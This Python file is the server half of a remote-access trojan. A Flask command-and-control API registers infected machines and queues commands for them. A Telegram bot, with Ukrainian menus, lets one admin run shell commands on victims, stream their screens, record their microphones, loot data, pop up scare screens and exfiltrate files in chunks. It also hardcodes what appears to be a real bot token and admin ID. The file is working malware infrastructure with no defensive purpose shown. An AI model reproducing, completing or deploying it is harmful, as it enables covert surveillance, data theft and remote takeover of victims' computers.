import os, time, uuid, json, threading, base64
from flask import Flask, request, jsonify
import telebot
from telebot import types

app = Flask(__name__)
TOKEN = "super-secret-123"

AGENTS = {}
STREAMS = {}
LOCK = threading.Lock()
DL_STATE = {}
LAST_AGENT = {}

BOT_TOKEN = "9035076175:AAELewbggE44sq9-YSlWSkxMU3GQcX4OM9o"
ADMIN_ID = 1808166954 
bot = telebot.TeleBot(BOT_TOKEN)

def is_admin(msg): return msg.from_user.id == ADMIN_ID
def auth(req): return req.headers.get("X-Token") == TOKEN or req.args.get("token") == TOKEN

@app.route("/api/register", methods=["POST"])
def register():
    if not auth(request): return "", 401
    body = request.get_json(force=True)
    aid = body.get("id") or uuid.uuid4().hex
    with LOCK:
        AGENTS[aid] = {"last": time.time(), "info": body, "queue": [], "results": []}
    return jsonify({"id": aid})

@app.route("/api/beat", methods=["POST"])
def beat():
    if not auth(request): return "", 401
    aid = request.args.get("id")
    with LOCK:
        a = AGENTS.get(aid)
        if not a: return jsonify({"cmd": None})
        a["last"] = time.time()
        cmds = a["queue"][:]
        a["queue"].clear()
    return jsonify({"cmd": cmds})

@app.route("/api/result", methods=["POST"])
def result():
    if not auth(request): return "", 401
    aid = request.args.get("id")
    body = request.get_json(force=True)
    with LOCK:
        a = AGENTS.get(aid)
        if a: a["results"].append({"ts": time.time(), "data": body})
    return jsonify({"ok": True})

@app.route("/api/push", methods=["POST"])
def push():
    if not auth(request): return "", 401
    body = request.get_json(force=True)
    with LOCK:
        if body["id"] in AGENTS: AGENTS[body["id"]]["queue"].append(body["cmd"])
    return jsonify({"ok": True})

@app.route("/api/list", methods=["GET"])
def lst():
    if not auth(request): return "", 401
    with LOCK:
        return jsonify({k: {"last": v["last"], "info": v["info"]} for k, v in AGENTS.items()})

@app.route("/api/results/<aid>", methods=["GET"])
def getres(aid):
    if not auth(request): return "", 401
    with LOCK:
        a = AGENTS.get(aid)
        if not a: return jsonify([])
        res = a["results"][:]
        a["results"].clear()
        return jsonify(res)

@app.route("/api/stream/<aid>", methods=["POST"])
def push_stream(aid):
    if not auth(request): return "", 401
    body = request.get_json(force=True)
    stype = body.get("type", "screen")
    with LOCK:
        if aid not in STREAMS: STREAMS[aid] = {}
        STREAMS[aid][stype] = body.get("img")
    return jsonify({"ok": True})

@app.route("/api/stream/<aid>", methods=["GET"])
def get_stream(aid):
    if not auth(request): return "", 401
    stype = request.args.get("type", "screen")
    with LOCK:
        return jsonify({"img": STREAMS.get(aid, {}).get(stype)})

@app.route("/")
def index(): return "Panel is running!"

# --- БОТ ---
@bot.message_handler(commands=['start'])
def start(message):
    if not is_admin(message): return
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    markup.add("📋 Список ПК", "🔄 Оновити")
    bot.send_message(message.chat.id, "Сутенер на зв'язку. Обирай дію:", reply_markup=markup)

@bot.message_handler(func=lambda msg: msg.text.startswith('shell:') or msg.text.startswith('dl:'))
def handle_direct_cmd(message):
    if not is_admin(message): return
    aid = LAST_AGENT.get(ADMIN_ID)
    if not aid:
        bot.send_message(message.chat.id, "Спочатку вибери агента через '📋 Список ПК'")
        return
    with LOCK:
        if aid in AGENTS: AGENTS[aid]["queue"].append(message.text)
    bot.send_message(message.chat.id, f"Команду відправлено агенту.")

@bot.message_handler(func=lambda msg: msg.text in ["📋 Список ПК", "🔄 Оновити"])
def list_agents(message):
    if not is_admin(message): return
    try:
        with LOCK:
            agents = {k: {"last": v["last"], "info": v["info"]} for k, v in AGENTS.items()}
        if not agents:
            bot.send_message(message.chat.id, "Нікого немає на зв'язку.")
            return
        markup = types.InlineKeyboardMarkup()
        for aid, a in agents.items():
            info = a.get("info", {})
            host = info.get("host", "?")
            user = info.get("user", "?")
            markup.add(types.InlineKeyboardButton(f"🟢 {host} / {user}", callback_data=f"agent_{aid}"))
        bot.send_message(message.chat.id, f"Знайдено {len(agents)} агентів:", reply_markup=markup)
    except Exception as e:
        bot.send_message(message.chat.id, f"Помилка: {e}")

@bot.callback_query_handler(func=lambda call: call.data.startswith("agent_"))
def agent_menu(call):
    if call.from_user.id != ADMIN_ID: return
    aid = call.data.split("_")[1]
    LAST_AGENT[ADMIN_ID] = aid
    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("🖥 Екран", callback_data=f"scr_{aid}"), types.InlineKeyboardButton("🎤 Мікрофон", callback_data=f"mic_{aid}"))
    markup.add(types.InlineKeyboardButton("📦 Злити дані", callback_data=f"loot_{aid}"), types.InlineKeyboardButton("💀 Скрімер", callback_data=f"scream_{aid}"))
    markup.add(types.InlineKeyboardButton("💻 Shell", callback_data=f"sh_{aid}"))
    bot.edit_message_text(f"Обрано агента {aid[:8]}...\nТепер можеш писати команди прямо в чат (наприклад: shell:whoami)", call.message.chat.id, call.message.message_id, reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith(("scr_", "mic_", "loot_", "scream_")))
def action_handler(call):
    if call.from_user.id != ADMIN_ID: return
    parts = call.data.split("_")
    action = parts[0]
    aid = parts[1]
    
    cmd_map = {"scr": "screen_stream:", "mic": "mic:", "loot": "loot:", "scream": "popup:"}
    cmd = cmd_map.get(action, "")
    
    try:
        with LOCK:
            if aid in AGENTS: AGENTS[aid]["queue"].append(cmd)
        bot.answer_callback_query(call.id, "Команду відправлено.")
        if action == "scr":
            threading.Thread(target=send_stream, args=(aid,), daemon=True).start()
    except Exception as e:
        bot.answer_callback_query(call.id, f"Помилка: {e}")

def send_stream(aid):
    with LOCK: AGENTS[aid]["queue"].append("screen_stream:")
    for _ in range(5):
        time.sleep(2)
        with LOCK: b64 = STREAMS.get(aid, {}).get("screen")
        if b64:
            try: bot.send_photo(ADMIN_ID, base64.b64decode(b64), disable_notification=True)
            except: pass
    with LOCK: AGENTS[aid]["queue"].append("stream_stop:")

def result_poller():
    while True:
        with LOCK: agents = list(AGENTS.keys())
        for aid in agents:
            with LOCK:
                a = AGENTS.get(aid)
                if not a: continue
                res = a["results"][:]
                a["results"].clear()
            
            for entry in res:
                for item in entry.get("data", []):
                    data = item.get("res", {})
                    cmd = item.get("cmd", "")
                    
                    if "out" in data:
                        bot.send_message(ADMIN_ID, f"`{data['out']}`", parse_mode="Markdown")
                    elif "img" in data:
                        try: bot.send_photo(ADMIN_ID, base64.b64decode(data["img"]))
                        except: pass
                    elif "file" in data:
                        try: bot.send_document(ADMIN_ID, base64.b64decode(data["file"]), visible_file_name=data.get("name", "file.bin"))
                        except: pass
                    elif "audio" in data:
                        try: bot.send_audio(ADMIN_ID, base64.b64decode(data["audio"]), visible_file_name="mic.wav")
                        except: pass
                    elif "saved" in data:
                        path = data["saved"]
                        bot.send_message(ADMIN_ID, f"⏳ Збираю та скачую файл: {path}")
                        with LOCK: AGENTS[aid]["queue"].append(f"dl:{path}")
                    elif "dl_start" in data:
                        name = data.get("name", "file.bin")
                        size = data.get("size", 0)
                        path = cmd.replace("dl:", "").strip()
                        DL_STATE[aid] = {"name": name, "size": size, "path": path, "buffer": b"", "offset": 0}
                        with LOCK: AGENTS[aid]["queue"].append(f"dl_chunk:{path}|0|{min(1024*1024*5, size)}")
                    elif "chunk" in data:
                        state = DL_STATE.get(aid)
                        if state:
                            chunk = base64.b64decode(data["chunk"])
                            state["buffer"] += chunk
                            state["offset"] += len(chunk)
                            if state["offset"] >= state["size"]:
                                bot.send_document(ADMIN_ID, state["buffer"], visible_file_name=state["name"])
                                del DL_STATE[aid]
                            else:
                                with LOCK: AGENTS[aid]["queue"].append(f"dl_chunk:{state['path']}|{state['offset']}|{min(1024*1024*5, state['size']-state['offset'])}")
        time.sleep(2)

threading.Thread(target=result_poller, daemon=True).start()

# --- ЗАПУСК БОТА З ЛОГАМИ ---
def run_bot():
    print("BOT POLLING STARTED...")
    while True:
        try:
            bot.polling(none_stop=True, timeout=60)
        except Exception as e:
            print(f"BOT ERROR: {e}")
            time.sleep(5)

threading.Thread(target=run_bot, daemon=True).start()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
